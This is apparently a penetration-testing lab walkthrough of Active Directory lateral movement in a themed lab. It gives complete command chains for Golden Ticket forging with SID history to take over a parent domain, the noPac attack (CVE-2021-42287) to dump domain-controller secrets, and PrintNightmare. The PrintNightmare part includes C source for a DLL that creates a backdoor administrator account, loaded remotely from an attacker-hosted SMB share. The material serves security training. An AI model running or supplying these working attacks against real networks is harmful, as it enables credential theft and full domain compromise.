# Lateral Movement
## Golden Ticket

### Child domain to parent

Dump NTLM hashes and Kerberos keys:

```shell
impacket-secretsdump robb.stark:sexywolfy@winterfell.north.sevenkingdoms.local
```

![north-golden-ticket-krbtgt](../../images/ad/goad/north-golden-ticket-krbtgt.png)

Get child domain SID:

```shell
nxc ldap winterfell.north.sevenkingdoms.local -u NORTH\\robb.stark -p sexywolfy --get-sid
```

![north-golden-ticket-child-domain-sid](../../images/ad/goad/north-golden-ticket-child-domain-sid.png)

Get parent domain SID:

```shell
nxc ldap kingslanding.sevenkingdoms.local -u NORTH\\robb.stark -p sexywolfy --get-sid
```

![north-golden-ticket-parent-domain-sid](../../images/ad/goad/north-golden-ticket-parent-domain-sid.png)

Forge a Golden Ticket:

```shell
impacket-ticketer -domain 'north.sevenkingdoms.local' -domain-sid 'S-1-5-21-3880070986-3446816858-598620870' -extra-sid 'S-1-5-21-1562319857-885082017-3582239089-519' -nthash '74997deb76cf0e9e1ea194f2092127e6' 'Administrator'
```

![north-golden-ticket-forging](../../images/ad/goad/north-golden-ticket-forging.png)

**Note**: in SID History (`-extra-sid`) has been set the parent domain (`sevenkingdoms.local`) Enterprise Administrators group's SID (`<domain SID>-519`).

Use the forged Golden Ticket to pwn the parent domain abusing implicit trust:

```shell
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass north.sevenkingdoms.local/Administrator@kingslanding.sevenkingdoms.local
```

![north-golden-ticket-pass-the-ticket](../../images/ad/goad/north-golden-ticket-pass-the-ticket.png)

## sAMAccountName (nopac)

### Manually

Enumerate DC for nopac:

```
nxc smb essos.local -u 'khal.drogo' -p 'horse' -M nopac
```

![essos-nopac-enumerate](../../images/ad/goad/essos-nopac-enumerate.png)

Add a new machine account:

```
impacket-addcomputer -computer-name 'horse$' -computer-pass 'password' -dc-host essos.local -domain-netbios essos.local 'essos.local/khal.drogo:horse'
```

![essos-nopac-addcomputer](../../images/ad/goad/essos-nopac-addcomputer.png)

Cleanup newly created machine account's SPNs:

```
python3 addspn.py --clear -t 'horse$' -u 'essos.local\khal.drogo' -p 'horse' 'meereen.essos.local'
```

![essos-nopac-clean-spns](../../images/ad/goad/essos-nopac-clean-spns.png)

Use `renameMachine.py` to rename the newly created machine account to the target domain controller name (without $):

```
python3 renameMachine.py -current-name 'horse$' -new-name 'meereen' -dc-ip 'essos.local' 'essos.local'/'khal.drogo':'horse' 
```

![essos-nopac-rename-computer](../../images/ad/goad/essos-nopac-rename-computer.png)

Request a TGT with the newly created machine account: 

```
impacket-getTGT -dc-ip 'essos.local' 'essos.local'/'meereen':'password'
```

![essos-nopac-req-tgt](../../images/ad/goad/essos-nopac-req-tgt.png)

Rename  back to its original name the machine account: 

```
python3 renameMachine.py -current-name 'meereen' -new-name 'horse$' -dc-ip 'essos.local' 'essos.local'/'khal.drogo':'horse'
```

![essos-nopac-rename-computer-back](../../images/ad/goad/essos-nopac-rename-computer-back.png)

Use the TGT to request a TGS with **S4U2Self**, abusing CVE-2021-42287; TGS will be wrongly be provided as if the TGT belong to the DC:

```
export KRB5CCNAME=meereen.ccache
impacket-getST -self -impersonate 'Administrator' -altservice 'cifs/meereen.essos.local' -k -no-pass -dc-ip 'essos.local' 'essos.local'/'meereen'
```

![essos-nopac-s4u2self](../../images/ad/goad/essos-nopac-s4u2self.png)

Use TGS to dump secrets from the DC:

```
export KRB5CCNAME=Administrator@cifs_meereen.essos.local@ESSOS.LOCAL.ccache
impacket-secretsdump -k -no-pass -dc-ip 'essos.local' @'meereen.essos.local'
```

![essos-nopac-secretdumps](../../images/ad/goad/essos-nopac-secretdumps.png)

Remove the machine account using Administrator hashes (`khal.drogo` has not enough privileges):

```
impacket-addcomputer -computer-name 'horse$' -computer-pass 'password' -dc-host essos.local -domain-netbios essos.local 'essos.local/Administrator' -hashes aad3b435b51404eeaad3b435b51404ee:b1794c0bfede743de3a1c22425c2c5e1 -delete 
```

![essos-nopac-remove-computer](../../images/ad/goad/essos-nopac-remove-computer.png)

### Automatically

Use `noPac.py` to automatically abuse nopac:

```
python3 noPac.py essos.local/khal.drogo:horse -dc-ip 10.1.0.12 --impersonate Administrator -dump
```

![essos-nopac-noPac](../../images/ad/goad/essos-nopac-noPac.png)

Manually remove the computer account using Administrator hashes since `khal.drogo` has not enough privileges to do it with `noPac.py`:

```
impacket-addcomputer -computer-name 'WIN-MKGPXET24EF$' -dc-host essos.local  'essos.local/Administrator' -hashes aad3b435b51404eeaad3b435b51404ee:b1794c0bfede743de3a1c22425c2c5e1 -delete
```

![essos-nopac-noPac-cleanup](../../images/ad/goad/essos-nopac-noPac-cleanup.png)
## PrintNightmare

Check if `essos.local` is vulnerable:

```shell
nxc smb meereen.essos.local -u 'khal.drogo' -p 'horse' -M printnightmare
```

![essos-printnightmare-check](../../images/ad/goad/essos-printnightmare-check.png)

Create a DLL that will create a backdoor user:

```c
#pragma comment(lib, "Netapi32.lib")
#include <windows.h> 
#include <lm.h>
#include <stdio.h>

void AddUserToWindows(const wchar_t *username, const wchar_t *password) {
    USER_INFO_1 ui;
    DWORD dwError = 0;

    // Initialize user information
    ui.usri1_name = (LPWSTR)username;
    ui.usri1_password = (LPWSTR)password;
    ui.usri1_priv = USER_PRIV_USER;  // Standard user (not admin by default)
    ui.usri1_home_dir = NULL;
    ui.usri1_comment = NULL;
    ui.usri1_flags = UF_SCRIPT; // Default user settings
    ui.usri1_script_path = NULL;

    // Add user
    NET_API_STATUS status = NetUserAdd(NULL, 1, (LPBYTE)&ui, &dwError);
    
    if (status == NERR_Success) {
        wprintf(L"User '%s' added successfully.\n", username);
    } else {
        wprintf(L"Failed to add user. Error code: %d\n", status);
    }
}

void AddUserToGroup(const wchar_t *username, const wchar_t *group) {
    LOCALGROUP_MEMBERS_INFO_3 lgmi;
    lgmi.lgrmi3_domainandname = (LPWSTR)username;

    // Add user to the specified group
    NET_API_STATUS status = NetLocalGroupAddMembers(NULL, group, 3, (LPBYTE)&lgmi, 1);
    
    if (status == NERR_Success) {
        wprintf(L"User '%s' added to group '%s' successfully.\n", username, group);
    } else {
        wprintf(L"Failed to add user to group '%s'. Error code: %d\n", group, status);
    }
}

int doSomeAction()
{
    const wchar_t *username = L"jack";  // Change this to the desired username
    const wchar_t *password = L"password"; // Change to a secure password
    const wchar_t *group = L"Administrators";   // Add user to Administrators group

    // Add the user
    AddUserToWindows(username, password);

    // Add user to the "Administrators" group
    AddUserToGroup(username, group);
    
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
        doSomeAction();
        break;
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

Compile the DLL:

```shell
x86_64-w64-mingw32-gcc -shared -o test.dll exploit.c -lnetapi32
```

Start a SMB server with Impacket's `smbserver` and use `PrintNightmare` to remotely install the DLL:

```shell
sudo impacket-smbserver -smb2support myshare ./

python3 printnightmare.py -dll '\\10.1.0.4\myshare\test.dll' 'khal.drogo:horse@meereen.essos.local'
```

![essos-printnightmare-exploit](../../images/ad/goad/essos-printnightmare-exploit.png)

![essos-printnightmare-smbserver](../../images/ad/goad/essos-printnightmare-smbserver.png)

Check installed DLLs:

```shell
python3 printnightmare.py -list 'khal.drogo:horse@meereen.essos.local'
```

![essos-printnightmare-list-drivers](../../images/ad/goad/essos-printnightmare-list-drivers.png)

Check if the attack was successful:

```shell
nxc smb meereen.essos.local -u 'jack' -p 'password' -x whoami
```

![essos-printnightmare-user-created](../../images/ad/goad/essos-printnightmare-user-created.png)

Cleanup drivers:

```shell
python3 printnightmare.py -delete -name 'Microsoft XPS Document Writer v5' 'jack:password@meereen.essos.local'
python3 printnightmare.py -list 'jack:password@meereen.essos.local'
```

![essos-printnightmare-cleanup-driver](../../images/ad/goad/essos-printnightmare-cleanup-driver.png)

Cleanup user:

```shell
nxc smb meereen.essos.local -u 'jack' -p 'password' -x 'net user jack /delete'
```

![essos-printnightmare-cleanup-user](../../images/ad/goad/essos-printnightmare-cleanup-user.png)
